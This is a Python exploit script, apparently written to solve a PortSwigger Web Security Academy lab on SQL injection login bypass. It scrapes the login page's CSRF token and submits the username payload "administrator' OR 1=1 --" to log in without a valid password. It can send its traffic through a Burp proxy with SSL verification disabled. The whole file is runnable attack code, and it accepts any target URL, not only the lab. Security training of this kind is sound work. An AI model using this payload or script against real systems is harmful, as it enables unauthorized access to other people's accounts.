# python sql_injection_solution_2.py -t https://0a2100ae034ab38680a20dc600b80060.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def exploit(self):
        login_url = self.url + '/login'

        get_login_res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(get_login_res.text)

        login_data = {
            "csrf": csrf_token,
            "username": "administrator' OR 1=1 --",
            "password": "test"
        }

        # Để request tự động Redirect thêm option
        # allow_redirects=True
        post_login_res = self.session.post(login_url, data=login_data, allow_redirects=True)

        return post_login_res.text

def main():
    parser = argparse.ArgumentParser(description="Lab: SQL injection vulnerability allowing login bypass")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)

    results = exploit_bot.exploit()
    print(f"\n[*] Results exploit")
    print(results)

if __name__ == "__main__":
    main()
